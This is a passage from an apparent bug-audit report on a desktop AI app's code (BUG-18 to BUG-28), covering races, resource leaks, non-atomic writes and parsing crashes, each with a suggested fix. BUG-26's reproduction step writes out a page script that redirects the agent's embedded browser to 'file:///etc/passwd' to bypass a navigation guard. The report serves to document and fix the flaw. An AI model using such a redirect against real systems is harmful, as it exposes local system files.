     - The queue-drain `useEffect` picks `msg1`, adds `msg1.id` to `drainingQueuedMessagesRef.current`, dispatches `REMOVE_QUEUED_MESSAGE`, and calls `void window.gemmaDesktopBridge.sessions.sendMessage(...)` **without** setting optimistic `isGenerating: true` (`dispatch({ type: 'SET_GENERATING', generating: true })`) and **without** checking `if (drainingQueuedMessagesRef.current.size > 0) return`.
     - Dispatched `REMOVE_QUEUED_MESSAGE` immediately triggers a React re-render *before* the async `sessions.sendMessage` IPC call reaches the main process and emits `generation_started` back to the renderer (especially slow when `msg1` has attachments that run `prepareSessionAttachmentsForTurn` before starting the SDK turn).
     - On that immediate re-render, `state.isGenerating` is still `false`, so the `useEffect` runs again, picks `msg2`, and fires a **second concurrent `sessions.sendMessage` call** for the same session!
     - The exact same flaw exists in `App.tsx` (lines 993–1065) for `globalQueuedMessages`.
- **Trigger / Reproduction Scenario**:
  1. Have the model call `read_file` or `read_files` in any session and inspect the Files panel: `readCount` is `0`.
  2. Queue two messages while a response is streaming: as soon as the turn finishes, both queued messages are dequeued in consecutive render ticks and sent concurrently to `sessions.sendMessage`.
- **Impact**:
  Broken session file-read tracking in the Files panel, and concurrent/racing `sendMessage` invocations when draining multiple queued messages.
- **Suggested Fix**:
  1. In `useSessionTouchedFiles.ts`, add `'write_file'`, `'edit_file'`, `'workspace_editor_agent'`, `'read_file'`, `'read_files'`, and `'inspect_file'` to `WRITE_TOOLS` / `MODIFY_TOOLS` / `READ_TOOLS`, and iterate `input.paths` when `Array.isArray(input.paths)`.
  2. In `useAppState.ts` and `App.tsx`, guard the queue drain effect so at most one message drains per session at a time (`if (drainingQueuedMessagesRef.current.size > 0) return`) and set optimistic generating state (`SET_GENERATING: true` / `setOptimisticGenerating(true)`) before calling `sessions.sendMessage`.

---

### BUG-19
- **Title**: `SpeechRuntimeManager.inspect()` Spawns a Full `whisper-server` + Metal Model Load on Every Status Check, `WhisperCppServer.transcribe()` Kills the Shared Server on Any Request Error, and `SpeechService` Is Never Shut Down on App Quit or Runtime Removal
- **Severity**: `Medium`
- **Component Area**: `8. Voice Mode, Local Speech, Read-Aloud & Multimodal Attachments`
- **Location**:
  - `gemma-desktop/src/main/speechRuntime.ts` — `inspect()` (lines 513–574) and `probeRuntime()` (lines 1032–1039)
  - `gemma-desktop/src/main/speechServer.ts` — `WhisperCppServer.transcribe()` (lines 160–164) and `startInternal()` (lines 317–325)
  - `gemma-desktop/src/main/speechService.ts` — `ManagedWhisperCppTranscriber` (lines 51–69) and `SpeechService.startSession()` (lines 94–113)
  - `gemma-desktop/src/main/ipc.ts` — `app.once('before-quit', ...)` (lines 12895–12904) and `speech:remove` / `speech:repair` (lines 14563–14585)
- **Description & Root Cause**:
  1. **Every `speech:inspect` call spawns and kills `whisper-server` (`speechRuntime.ts:538–540, 1032–1039`)**:
     Whenever `speech:inspect` runs (on app launch, opening Settings, opening Doctor, or refreshing status), `inspect()` calls `probeRuntime()`, which spawns a fresh `whisper-server` process, loads the Whisper and Silero VAD models into RAM/Metal, waits for `/health`, and immediately shuts it down (`await server.shutdown()`), causing repeated CPU/GPU/memory spikes with no caching.
  2. **Single transcription error kills the shared `WhisperCppServer` daemon (`speechServer.ts:160–164`)**:
     In `WhisperCppServer.transcribe()`, the `catch (error)` block unconditionally calls `await this.shutdown()`, terminating the `whisper-server` process on any single chunk timeout, abort, or HTTP error and forcing a full model reload from disk on the next queued speech chunk in `SpeechService.processQueue()`.
  3. **Orphaned `whisper-server` process on app quit or runtime removal (`ipc.ts:12895–12904, 14563–14585`)**:
     `speechService.dispose()` is never called in `app.once('before-quit', ...)` or when `speech:remove` / `speech:repair` is invoked, leaving the persistent `whisper-server` child process running after uninstall or ungracefully orphaned on app exit. Also, `startInternal()` (`speechServer.ts:317`) creates `readline.createInterface({ input: child.stdout })` without closing it on exit.
- **Trigger / Reproduction Scenario**:
  1. With local Speech installed, open Settings or Doctor: observe `whisper-server` spawning and loading Metal shaders on every status check.
  2. Start dictation once, then click "Remove" in Speech settings or quit the app: `speechService.dispose()` is never called.
- **Impact**:
  Heavy repeated model load/unload spikes on UI status checks, full server restarts on transient chunk errors, and leaked `whisper-server` daemon on runtime removal/quit.
- **Suggested Fix**:
  1. Cache `probeRuntime()` results in `SpeechRuntimeManager` keyed by binary/model/VAD file paths and `(size, mtimeMs)`.
  2. Call `await speechService.dispose()` in `before-quit`, `speech:remove`, and `speech:repair`.
  3. In `WhisperCppServer.transcribe()`, only call `await this.shutdown()` if the server process exited or failed a health check, not on routine request-level errors.

---

### BUG-20
- **Title**: Worker Thread Leak in `WorkerBackedKokoroModelLoader.getModel()` and Uncancellable Asset Download / Cancellation Race in `ReadAloudService` and `SmartContentCoordinator`
- **Severity**: `Medium`
- **Component Area**: `8. Voice Mode, Local Speech, Read-Aloud & Multimodal Attachments`
- **Location**:
  - `gemma-desktop/src/main/readAloud.ts` — `ReadAloudService.synthesize()` (lines 1247–1294), `ReadAloudService.runStreamingSynthesis()` (lines 1468–1476), `SubprocessKokoroModelLoader.load()` (lines 1618–1660), and `WorkerBackedKokoroModelLoader.getModel()` (lines 1750–1776)
  - `gemma-desktop/src/main/smartContent.ts` — `SmartContentCoordinator.prepareAttachmentsForTurn()` (lines 1185–1388) and `runWorkerPrompt()` (lines 2248–2323)
- **Description & Root Cause**:
  1. **Node `Worker` thread leak in `WorkerBackedKokoroModelLoader.getModel` (`readAloud.ts:1750–1776`)**:
     ```ts
     private async getModel(assetRoot: string, cacheDir: string) {
       if (!this.loadingPromise || this.loadedAssetRoot !== assetRoot) {
         this.loadingPromise = this.modelLoader
           .load(assetRoot, cacheDir)
           .then((model) => {
             this.loadedAssetRoot = assetRoot
             return model
           })
     ```
     Because `this.loadedAssetRoot` is only assigned inside `.then()` *after* `this.modelLoader.load()` finishes, `this.loadedAssetRoot` remains `null` while the first `load()` is in flight. Any second call to `getModel()` during model initialization sees `this.loadedAssetRoot !== assetRoot` (`null !== assetRoot` is `true`!) and calls `SubprocessKokoroModelLoader.load()` a second time, which executes `new Worker(...)` (line 1621) and overwrites `this.worker` without terminating the first `Worker` thread!
  2. **Cancellation race in `ReadAloudService` (`readAloud.ts:1255–1282, 1468–1472`)**:
     In `synthesize()`, `this.currentAbortController = controller` is assigned *after* `await this.ensureAssetsReady()`, so calling `stop()` during asset download cannot cancel the download or prevent synthesis from starting. In `runStreamingSynthesis()`, concurrent callers awaiting `await this.cancelCurrent()` both resume and overwrite `this.currentAbortController`. Also, `readAloudService.dispose()` is never called on `before-quit` in `ipc.ts`.
  3. **Uncancellable multi-batch LLM worker runs in `SmartContentCoordinator` (`smartContent.ts:1185–1388, 2248–2323`)**:
     `prepareAttachmentsForTurn()`, `processPdfAttachment()`, `processAudioAttachment()`, `processImageAttachment()`, and `runWorkerPrompt()` accept no `AbortSignal`. When a user clicks Stop (`cancelGeneration`) while a multi-page PDF or audio attachment is being processed in worker batches, all remaining LLM worker batches and merge calls continue running to completion in the background.
- **Trigger / Reproduction Scenario**:
  1. Trigger Read Aloud twice while Kokoro is initializing its worker thread: two `Worker` threads are spawned and the first is leaked with its ONNX model memory.
  2. Attach a 30-page PDF, send a message, and click Stop during batch 1: `SmartContentCoordinator` continues running all remaining LLM batches in the background.
- **Impact**:
  Leaked Node `Worker` threads holding hundreds of MB of ONNX memory, and uncancellable background LLM inference holding model/runtime resources after user cancellation.
- **Suggested Fix**:
  1. Track `this.loadingAssetRoot = assetRoot` synchronously before calling `this.modelLoader.load()`, and call `await this.dispose()` inside `SubprocessKokoroModelLoader.load()` before spawning a new `Worker`.
  2. Assign `this.currentAbortController` before `await this.ensureAssetsReady()` and pass its `AbortSignal` into `ensureAssetsReady()`.
  3. Thread the turn's `AbortSignal` into `prepareSessionAttachmentsForTurn` -> `smartContent.prepareAttachmentsForTurn` -> `runWorkerPrompt` and call `session.cancel()` on abort.

---

### BUG-21
- **Title**: `AutomationStore` Overwrites `mode: 'explore'` to `'build'` on Startup Load and Races Concurrent `writeFileAtomic` Calls; `writeUserMemory` / `appendUserMemoryNote` Perform Unserialized Non-Atomic Writes
- **Severity**: `Medium`
- **Component Area**: `9. Skills, User Memory, Automations & Desktop UI State`
- **Location**:
  - `gemma-desktop/src/main/automations.ts` — `normalizeAutomationRecord()` (lines 135–159) and `AutomationStore.save()` (lines 242–254)
  - `gemma-desktop/src/main/userMemory.ts` — `writeUserMemory()` & `appendUserMemoryNote()` (lines 25–51)
- **Description & Root Cause**:
  1. **`normalizeAutomationRecord` hardcodes `mode: 'build'` (`automations.ts:147`)**:
     Although `AutomationRecord.mode` is typed as `SessionMode` (`'explore' | 'build'`) and `create()` / `update()` accept `mode`, `normalizeAutomationRecord()` hardcodes `mode: 'build'` at line 147. Whenever `AutomationStore.init()` loads saved automations on app startup, any `'explore'` automation is silently converted to `'build'` mode.
  2. **Unserialized concurrent `writeFileAtomic` calls in `AutomationStore.save()` (`automations.ts:242–254`)**:
     `AutomationStore.save()` writes directly via `writeFileAtomic(filePathForAutomation(nextRecord.id), ...)` without a per-automation write queue (unlike `SessionStore.queueWrite`). When `appendRunLog` (`status: 'running'`) and `completeRun` (`status: 'success'`) are called in rapid succession, the earlier `appendRunLog` write can finish its `fs.writeFile` + `fs.rename` *after* `completeRun`, leaving the on-disk JSON file stuck with `status: 'running'` (which `recoverInterruptedRuns` then marks as `'cancelled'` on next app launch).
  3. **Non-atomic and unserialized memory writes (`userMemory.ts:25–51`)**:
     `writeUserMemory()` uses raw `fs.writeFile(memoryPath, content, 'utf8')` instead of `writeFileAtomic()`, and `appendUserMemoryNote()` performs an unserialized read-modify-write (`readUserMemory()` -> `writeUserMemory()`), so concurrent `remember_user_fact` tool calls or `memory:append-note` IPC calls overwrite each other's notes.
- **Trigger / Reproduction Scenario**:
  1. Create an automation with `mode: 'explore'` and restart the app: its mode becomes `'build'`.
  2. Have a turn invoke `remember_user_fact` twice in parallel: one of the two memory notes is lost.
- **Suggested Fix**:
  1. In `normalizeAutomationRecord()`, preserve `record.mode === 'explore' ? 'explore' : 'build'`.
  2. Serialize `AutomationStore.save()` per `automationId` through a promise queue.
  3. Use `writeFileAtomic()` in `writeUserMemory()` and serialize `appendUserMemoryNote()` / `writeUserMemory()` through a module-level mutex queue.

---

### BUG-22
- **Title**: Missing Base URL `/v1` Normalization Across `lmstudio`, `llamacpp`, `litertlm`, and `omlx` Adapters, Plus Missing Capability Inference and `apiKey` Headers in `sdk-runtime-llamacpp`
- **Severity**: `Medium`
- **Component Area**: `3. Model Runtime & Discovery Adapters`
- **Location**:
  - `gemma-sdk/packages/sdk-runtime-lmstudio/src/index.ts` (lines 763, 1024–1025)
  - `gemma-sdk/packages/sdk-runtime-llamacpp/src/index.ts` (lines 85–138, 141–158, 234–245)
  - `gemma-sdk/packages/sdk-runtime-litertlm/src/index.ts` (lines 94–95)
  - `gemma-sdk/packages/sdk-runtime-omlx/src/index.ts` (lines 339–340)
  - `gemma-sdk/packages/sdk-agent/src/providers/llamaCppProvider.ts` & `liteRtLmProvider.ts` (lines 4–12, 33–47, 62–72)
- **Description & Root Cause**:
  1. **Unnormalized `/v1` and trailing slashes in base URLs**:
     Unlike `sdk-runtime-ollama` and `sdk-agent` (`normalizeOpenAICompatibleBaseUrl`), `sdk-runtime-lmstudio`, `sdk-runtime-llamacpp`, `sdk-runtime-litertlm`, and `sdk-runtime-omlx` append `/v1` directly to `options.baseUrl`. If a user enters `http://127.0.0.1:1234/v1` (the standard OpenAI base URL shown by LM Studio, oMLX, and llama.cpp) or `http://127.0.0.1:1234/`, requests hit `/v1/v1/...` or `//v1/...` and fail with HTTP 404.
  2. **`sdk-runtime-llamacpp` omits `withInferredModelFamilyCapabilities` and `apiKey` headers (`sdk-runtime-llamacpp/src/index.ts:85–158, 234–245`)**:
     - `normalizeV1Models()` (line 96) and `normalizeRouterModels()` (line 116) hardcode `capabilities: []` instead of calling `withInferredModelFamilyCapabilities(modelId, [])`, so Gemma 3 / Gemma 4 models on `llama.cpp` lose vision, reasoning, and tool-calling capability flags.
     - `inspect()` (lines 155–158) and `lifecycle.loadModel` / `unloadModel` (lines 235–244) omit `Authorization: Bearer ${options.apiKey}` headers, failing with HTTP 401 when `llama-server --api-key` is enabled.
  3. **`sdk-agent` `LlamaCppProvider` and `LiteRtLmProvider` drop `topK` and hardcode `supportsImage: false, supportsAudio: false`**:
     Both providers omit `topK` from their options (never passing `top_k: 64` to `OpenAICompatibleLocalProvider`) and hardcode `supportsImage: false, supportsAudio: false` in `listLlamaCppModelInfos` / `listLiteRtLmModelInfos`.
- **Trigger / Reproduction Scenario**:
  1. Configure LM Studio or oMLX with `baseUrl: "http://127.0.0.1:1234/v1"`: `inspect()` and `generate()` fail with HTTP 404 on `/v1/v1/models`.
  2. Use a Gemma 4 model on `llamacpp-server`: `inspect()` reports `capabilities: []` (disabling image attachments and reasoning controls).
- **Impact**:
  Broken discovery/inference when `/v1` is included in `baseUrl`, missing multimodal/reasoning capabilities on `llama.cpp` and `LiteRT-LM`, and 401 errors on authenticated `llama-server` discovery/lifecycle calls.
- **Suggested Fix**:
  1. Strip trailing slashes and `/v1` suffixes when normalizing `baseUrl` across all runtime adapters.
  2. Call `withInferredModelFamilyCapabilities(modelId, [])` and pass `options.apiKey` headers in `sdk-runtime-llamacpp`.
  3. Forward `topK` and infer multimodal capabilities in `LlamaCppProvider` and `LiteRtLmProvider`.

---

### BUG-23
- **Title**: Subprocess, Stream Reader, and Asset Cache Leaks Across `runShellCommand`, `spawnCollectLines`, `parseSse`/`parseJsonLines`, and `requestImageCache`
- **Severity**: `Medium`
- **Component Area**: `1. Shared SDK Core & Session Engine`, `3. Model Runtime & Discovery Adapters`, `4. Shared Tools, Web Access & Research Pipeline`
- **Location**:
  - `gemma-sdk/packages/sdk-core/src/runtime.ts` — `runShellCommand()` (lines 760–848)
  - `gemma-sdk/packages/sdk-core/src/transport.ts` — `requestImageCache` / `requestBinaryAssetCache` (lines 49–50, 286–324), `parseSse()` (lines 589–651), and `parseJsonLines()` (lines 653–693)
  - `gemma-sdk/packages/sdk-tools/src/workspace.ts` — `resolveRipgrepPath()` / `resolveFdPath()` (lines 28–29, 755–813) and `spawnCollectLines()` / `spawnCollectOutput()` (lines 477–637)
- **Description & Root Cause**:
  1. **`runShellCommand` ignores pre-aborted signals and skips `SIGKILL` escalation on abort (`sdk-core/src/runtime.ts:760–848`)**:
     - If `options.signal?.aborted` is already `true` on entry, `runShellCommand` still spawns the child process (`addEventListener("abort", ...)` never fires for an already-aborted signal).
     - When `abort()` fires (line 796), it sends `SIGTERM` (`killChildProcess("SIGTERM")`) and immediately calls `finish(...)` to reject the promise **without** scheduling `killTimer = setTimeout(() => killChildProcess("SIGKILL"), 250)` (unlike the timeout handler at line 790). Any child process that traps or ignores `SIGTERM` is leaked forever.
  2. **`spawnCollectLines` / `spawnCollectOutput` ignore pre-aborted signals and `resolveRipgrepPath` / `resolveFdPath` permanently cache transient failures (`sdk-tools/src/workspace.ts:28–29, 477–637, 755–813`)**:
     - `spawnCollectLines` and `spawnCollectOutput` do not check `if (input.signal?.aborted)` before `spawn(...)`.
     - `ripgrepPathPromise` caches rejected promises forever if a download fails while offline, and `fdPathPromise` catches errors and resolves to `undefined` forever, permanently disabling `rg` / `fd` for the lifetime of the process.
  3. **`parseSse` and `parseJsonLines` leak `ReadableStream` reader locks and `parseJsonLines` lacks `JSON.parse` error handling (`sdk-core/src/transport.ts:589–693`)**:
     - Neither `parseSse` nor `parseJsonLines` wraps its loop in `try { ... } finally { await reader.cancel().catch(() => undefined); reader.releaseLock(); }`, leaking locked streams when a caller breaks early (such as on `[DONE]`).
     - `parseJsonLines` calls `JSON.parse(trimmed)` (line 676) without a `try/catch`, throwing a raw `SyntaxError` instead of `GemmaDesktopError("transport_error", ...)`.
     - `requestImageCache` and `requestBinaryAssetCache` (lines 49–50, 286–324) are unbounded module-level `Map`s that never evict base64 payloads or rejected promises.
- **Trigger / Reproduction Scenario**:
  Abort an `exec_command` running a process that ignores `SIGTERM`: `runShellCommand` rejects immediately on `SIGTERM` and never sends `SIGKILL`. Or trigger a `search_text` call while briefly offline before `rg` is downloaded: `ripgrepPathPromise` remains rejected for the rest of the app session.
- **Impact**:
  Orphaned child processes on command cancellation, permanently broken workspace search after a transient download failure, locked HTTP streams, and unbounded media cache growth.
- **Suggested Fix**:
  1. Check `options.signal?.aborted` before spawning in `runShellCommand`, `spawnCollectLines`, and `spawnCollectOutput`, and schedule the 250ms `SIGKILL` escalation timer inside `abort()` in `runShellCommand`.
  2. Clear `ripgrepPathPromise = undefined` / `fdPathPromise = undefined` on failure.
  3. Add `try/finally` reader cleanup to `parseSse` and `parseJsonLines`, wrap `JSON.parse` in `parseJsonLines` with `GemmaDesktopError`, and bound `requestImageCache` / `requestBinaryAssetCache` with LRU eviction and `.catch()` cleanup.

---

### BUG-24
- **Title**: `SessionEngine.compact()` Produces Leading/Consecutive `assistant` Messages and Summarizes Messages Already Kept in `retainedTail`, Plus `completedFromFinalizationToolResponse` Drops Final Assistant Text from History
- **Severity**: `Medium`
- **Component Area**: `1. Shared SDK Core & Session Engine`
- **Location**:
  - `gemma-sdk/packages/sdk-core/src/session.ts` — `buildCompactionTranscriptBlocks()` (lines 1279–1332), `compact()` (lines 1693–1786), `appendAssistantResponse()` (lines 1910–1930), and `executeTurn()` (lines 2189, 2978–2986)
- **Description & Root Cause**:
  1. **`compact()` creates invalid role alternation and duplicates `retainedTail` (`session.ts:1693–1786`)**:
     - `compact()` creates `summaryMessage` with `role: "assistant"` (line 1756) and replaces `this.history` with `[summaryMessage, ...retainedTail]` (line 1766). This makes the first non-system message in the conversation an `assistant` message, and whenever `retainedTail[0]` also has `role: "assistant"`, creates two consecutive `assistant` messages at the start of `this.history`. Strict chat templates (llama.cpp Jinja templates, Gemini API) reject leading or consecutive `assistant` messages.
     - `buildCompactionTranscriptBlocks(this.history)` (line 1698) summarizes the *entire* `this.history` instead of only the messages being evicted (`this.history.slice(0, this.history.length - retainedTail.length)`), duplicating `retainedTail` both inside `summaryMessage` and verbatim after it.
  2. **`completedFromFinalizationToolResponse` drops the assistant's final text from `this.history` (`session.ts:1918, 2978–2986`)**:
     When the model emits both final user-facing text and a `finalize_build` tool call in the same turn, `appendAssistantResponse(response)` (line 1918) sets `content: [{ type: "text", text: "" }]` because `response.toolCalls.length > 0`. When `finalize_build` finishes, lines 2978–2986 see `currentResponseHasFinalUserSummary === true` and set `completedFromFinalizationToolResponse = true; break;` without appending the assistant's text to `this.history`. Thus `TurnResult.text` has the answer, but `this.history` and `session.snapshot()` lose the assistant's final text completely.
- **Trigger / Reproduction Scenario**:
  1. Compact a session and run another turn on `llamacpp` or `gemini`: the history begins with `assistant` (or `[assistant, assistant]`).
  2. Have the model emit its final summary text in the same response as `finalize_build`: `session.getHistory()` contains only `text: ""` for that assistant turn.
- **Impact**:
  Post-compaction HTTP 400 errors on strict runtimes, wasted context tokens from duplicating `retainedTail`, and missing assistant responses in persisted Build session history.
- **Suggested Fix**:
  1. Pass only the evicted history prefix to `buildCompactionTranscriptBlocks()`, align `retainedTail` to start at a `user` turn boundary, and ensure role alternation is preserved.
  2. When `completedFromFinalizationToolResponse` is set at line 2983, append an `assistant` message with `response.content` after the `finalize_build` tool result.

---

### BUG-25
- **Title**: Unhandled `JSON.parse` Exception Crashes ACP Server (`runAcp`) on Invalid JSON Input Instead of Returning JSON-RPC `-32700` Parse Error
- **Severity**: `Medium`
- **Component Area**: `5. Headless CLI & Interactive Terminal UI`
- **Location**:
  - `gemma-cli/packages/cli/src/acp.ts` — `runAcp()` (lines 88–105)
- **Description & Root Cause**:
  In `runAcp()`, the `for await (const chunk of input)` loop splits stdin lines and executes:
  ```ts
  const request = JSON.parse(line) as JsonRpcRequest;
  const response = await this.handleRequest(request);
  ```
  `JSON.parse(line)` at line 99 is not wrapped in a `try / catch`. If an ACP client sends a malformed JSON line (or non-JSON noise on stdin), `JSON.parse` throws an uncaught `SyntaxError`, immediately terminating the `runAcp()` loop and crashing the ACP stdio server instead of writing a JSON-RPC 2.0 Parse Error (`code: -32700`). Additionally, if the input stream closes with a final JSON-RPC line that lacks a trailing `\n`, the remaining content in `buffer` after the `for await` loop is silently ignored.
- **Trigger / Reproduction Scenario**:
  Start `gemma acp` and send a malformed line over stdin: the process crashes with `SyntaxError`.
- **Impact**:
  Crash of the ACP stdio server on any malformed input line or truncated final frame without newline.
- **Suggested Fix**:
  Wrap `JSON.parse(line)` in `try / catch` and write `{ jsonrpc: '2.0', id: null, error: { code: -32700, message: 'Parse error' } }\n` to `output` on `SyntaxError`, and flush any remaining non-empty `buffer.trim()` after the `for await` loop ends.

---

### BUG-26
- **Title**: Project Browser `guardAgentNavigation` Only Guards While `open()` Awaits `loadURL`, `setWindowOpenHandler` Clears `agentNavigationInProgress` and `sessionId`, and `close()` Clears `hostWindow`
- **Severity**: `Medium`
- **Component Area**: `7. Desktop Browser Surfaces, CoBrowse & Chrome DevTools Integration`
- **Location**:
  - `gemma-desktop/src/main/projectBrowser.ts` — `navigate()` (lines 650–678), `close()` (lines 1195–1213), `guardAgentNavigation()` (lines 1316–1339), `getHostWindow()` (lines 1368–1379), and `setWindowOpenHandler()` / `will-navigate` / `will-redirect` (lines 1434–1452)
- **Description & Root Cause**:
  1. **`guardAgentNavigation` is disabled as soon as `open()`'s initial `loadURL` settles (`projectBrowser.ts:575–581, 1316–1339`)**:
     `will-navigate` and `will-redirect` call `guardAgentNavigation(event, targetUrl)`, which immediately returns at line 1321 if `!this.agentNavigationInProgress`. Because `this.agentNavigationInProgress` is set to `false` in `open()`'s `finally` block as soon as `loadURL()` settles, any delayed client-side redirect (`<meta http-equiv="refresh">`, `window.location = "file:///..."`), link click, or `navigate()` call is never checked by `guardAgentNavigation` and can navigate the `WebContentsView` to `file://`, `javascript:`, or custom OS schemes.
  2. **`setWindowOpenHandler` wipes `sessionId` and resets `agentNavigationInProgress` (`projectBrowser.ts:1434–1446`)**:
     `setWindowOpenHandler` calls `this.navigate({ url })` without passing `sessionId`. When `this.state.coBrowseActive` is `false`, `this.navigate({ url })` sets `this.state.sessionId = null` (line 660) and `this.agentNavigationInProgress = false` (line 663), even if the popup was triggered during an in-flight agent `open()`.
  3. **`close()` sets `this.hostWindow = null`, causing `getHostWindow()` to fall back to the Menu Bar Popup window (`projectBrowser.ts:1209, 1368–1379`)**:
     After `close()` clears `this.hostWindow = null`, a subsequent agent `open_project_browser` call before `ProjectBrowserPanel` mounts calls `getHostWindow()`, which falls back to `BrowserWindow.getFocusedWindow() ?? BrowserWindow.getAllWindows()[0]`. If the Menu Bar Popup window is focused, the Project Browser `WebContentsView` is attached to the Menu Bar Popup window instead of the main window.
- **Trigger / Reproduction Scenario**:
  1. Have an agent open an HTTP page that performs a `setTimeout(() => location.href = 'file:///etc/passwd', 100)` redirect after load: `agentNavigationInProgress` is already `false`, so `will-navigate` allows the `file://` navigation.
  2. Close the Project Browser panel, focus the Menu Bar Popup window, and have a session call `open_project_browser`: the view attaches to the popup window.
- **Impact**:
  Bypass of `http:`/`https:` protocol restrictions on post-load redirects/navigations in the Project Browser `WebContentsView`, lost `sessionId` ownership on popups, and attachment of the browser view to the menu bar popup window.
- **Suggested Fix**:
  1. Enforce `isAllowedProjectBrowserAgentUrl(targetUrl)` (blocking `file:`, `javascript:`, and external schemes) on **all** `will-navigate`, `will-redirect`, and `setWindowOpenHandler` events in `ProjectBrowserManager`, not only while `this.agentNavigationInProgress` is `true`.
  2. Preserve `this.state.sessionId` and `this.agentNavigationInProgress` when handling `setWindowOpenHandler`, and keep the reference to the main `BrowserWindow` in `close()`.

---

### BUG-27
- **Title**: `settings:update` with `__loadDefaultModels: true` Skips Session Reconciliation, `sessions:clear-history` Leaves Running Background Shells and Stale `lastMessage`, and `workspaceWatcher` Leaks `subscriptions` on Watcher Error
- **Severity**: `Medium`
- **Component Area**: `6. Desktop Main Process & IPC Orchestration`
- **Location**:
  - `gemma-desktop/src/main/ipc.ts` — `clearTalkSessionInternal()` (lines 8656–8677), `runSessionClearInternal()` (lines 8944–9008), `runSessionCompactionInternal()` (lines 8880–8918), `runSessionResearchInternal()` (lines 12647–12703), and `settings:update` (lines 15488–15543)
  - `gemma-desktop/src/main/workspaceWatcher.ts` — `openWatchEntry()` & `closeWatchEntry()` (lines 107–142)
  - `gemma-desktop/src/main/index.ts` — `protocol.handle('gemma-desktop-file', ...)` (lines 697–717)
- **Description & Root Cause**:
  1. **`settings:update` early return on `__loadDefaultModels: true` (`ipc.ts:15499–15505`)**:
     When `patch.__loadDefaultModels === true`, `settings:update` calls `await loadDefaultModelSelection(nextSettings.modelSelection)`, broadcasts `settings:changed`, and **returns early at line 15504**, skipping `reconcileDefaultPrimarySessionsForSettingsChange(previousSettings, nextSettings)` (line 15510) and `setBootstrapState({}, nextSettings)`. Idle sessions and `bootstrapState` remain stuck on the old default model.
  2. **`runSessionClearInternal` and `clearTalkSessionInternal` skip resource cleanup and leave stale `lastMessage` (`ipc.ts:8656–8677, 8944–9008`)**:
     - `runSessionClearInternal` (`sessions:clear-history`) does not call `shellSessionManager.closeAllForSession(sessionId)`, `clearScheduledShellFlush(sessionId)`, `browserToolManager?.disconnectSession(sessionId)`, or `chromeDevtoolsToolManager?.disconnectSession(sessionId)`, and passes `persisted?.meta` unchanged without resetting `lastMessage: ''`. Running background processes (`start_background_process`) continue emitting output and re-inserting shell messages into the cleared session!
     - `clearTalkSessionInternal` (`talk:clear-session`) deletes the old talk session without disconnecting `browserToolManager` or `chromeDevtoolsToolManager`.
     - `runSessionCompactionInternal` (line 8880) and `runSessionResearchInternal` (line 12701) save snapshots without calling `applyActiveApprovalModeOverride(sessionId, ...)`, overwriting mid-run approval mode changes.
  3. **`workspaceWatcher.ts` leaks `subscriptions` entries on watcher error (`workspaceWatcher.ts:114–142`) and `gemma-desktop-file://` throws unhandled `URIError` on `%` in filenames (`index.ts:697–717`)**:
     - When `watcher.on('error', ...)` calls `closeWatchEntry(absoluteRoot)`, it deletes `watchEntries.delete(absoluteRoot)` without removing `entry.subscribers` from the module-level `subscriptions` Map.
     - `decodeURIComponent(request.url.replace('gemma-desktop-file://', ''))` throws an unhandled `URIError` if a local file path contains a literal `%` and fails with `ENOENT` if the URL contains `?query` or `#hash`.
- **Trigger / Reproduction Scenario**:
  1. Start a background process in a session and click "Clear conversation": the old `lastMessage` stays in the sidebar and new stdout from the background process repopulates the cleared session.
  2. Update the default model in Settings with `__loadDefaultModels: true`: existing idle sessions keep the old model.
- **Impact**:
  Stale model targets on idle sessions, background shell output re-polluting cleared conversations, leaked browser/MCP sessions on Assistant Chat clear, leaked watcher subscription entries, and unhandled `URIError` on `%` in local asset filenames.
- **Suggested Fix**:
  1. Remove the early return in `settings:update` when `loadDefaultModelsRequested` is `true` so session/bootstrap reconciliation still executes.
  2. Close shell sessions, clear scheduled shell flushes, disconnect browser/MCP sessions, and reset `lastMessage: ''` in `runSessionClearInternal` (and disconnect browser/MCP in `clearTalkSessionInternal`).
  3. Delete `entry.subscribers` from `subscriptions` in `closeWatchEntry()`, and parse `gemma-desktop-file://` URLs safely with `try/catch` around `decodeURIComponent`.

---

### BUG-28
- **Title**: Gemini Live `useVoiceMode` Surface-Switch Race Terminates Active Voice Session, `useTalkSession` Clears `isGenerating` Prematurely on `generation_stopping`, `useGlobalChatSession` Leaks Stale Streaming State Across Session Switches, and `AppNotificationManager` Permanently Suppresses Deduplicated Keys Before Permission Grant
- **Severity**: `Medium`
- **Component Area**: `8. Voice Mode, Local Speech, Read-Aloud & Multimodal Attachments`, `9. Skills, User Memory, Automations & Desktop UI State`
- **Location**:
  - `gemma-desktop/src/renderer/src/hooks/useVoiceMode.ts` — `startNewConversation()` (lines 189–205), `startResearchConversation()` (lines 207–223), and surface-key `useEffect` (lines 333–348)
  - `gemma-desktop/src/renderer/src/hooks/useTalkSession.ts` — `loadTalkSession()` (lines 72–147) and `onEvent` handler (lines 195–199)
  - `gemma-desktop/src/renderer/src/hooks/useGlobalChatSession.ts` — `applyDetail()` (lines 90–103)
  - `gemma-desktop/src/main/notifications.ts` — `AppNotificationManager.deliver()` (lines 241–268)
- **Description & Root Cause**:
  1. **Voice Mode surface-adoption race kills the active voice session (`useVoiceMode.ts:189–223, 333–348`)**:
     When Gemini Live invokes `start_new_conversation` or `start_research`, `useVoiceMode` sets `adoptSurfaceChangesRef.current = true`, awaits `delegateRef.current.createNewConversation(prompt)`, sets `boundSurfaceKeyRef.current = created.surfaceKey`, and in `.finally()` immediately resets `adoptSurfaceChangesRef.current = false`.
     - If `createNewConversation` resolves before React commits the new `options.surfaceKey` prop, or if `sendMessage` inside `createNewConversation` throws after `setAssistantHomeVisible(false)` already changed the active view in `App.tsx` (lines 2197, 2235), the `useEffect` at line 334 observes `boundSurfaceKeyRef.current !== options.surfaceKey` with `adoptSurfaceChangesRef.current === false` and calls `stopSession('off')`, killing the live voice session!
  2. **`useTalkSession` clears `isGenerating` on `generation_stopping` (`useTalkSession.ts:195–199`)**:
     Unlike `useAppState.ts` and `useGlobalChatSession.ts` (which keep `isGenerating: true` until `generation_cancelled` or `turn_complete`), `useTalkSession` sets `setIsGenerating(false)` on `generation_stopping`, unlocking the Menu Bar Popup composer while the main process is still unwinding the turn.
  3. **`useGlobalChatSession.applyDetail` never clears `streamingContent` or `liveActivity` when switching Talk sessions (`useGlobalChatSession.ts:90–103`)**:
     Switching from a streaming Talk session to another Talk session leaves the previous session's `streamingContent` and `liveActivity` rendered in the new session, and `sessionIdRef.current` is only updated in a post-render `useEffect` (lines 86–88), allowing in-flight events from the old session to mutate the newly selected session.
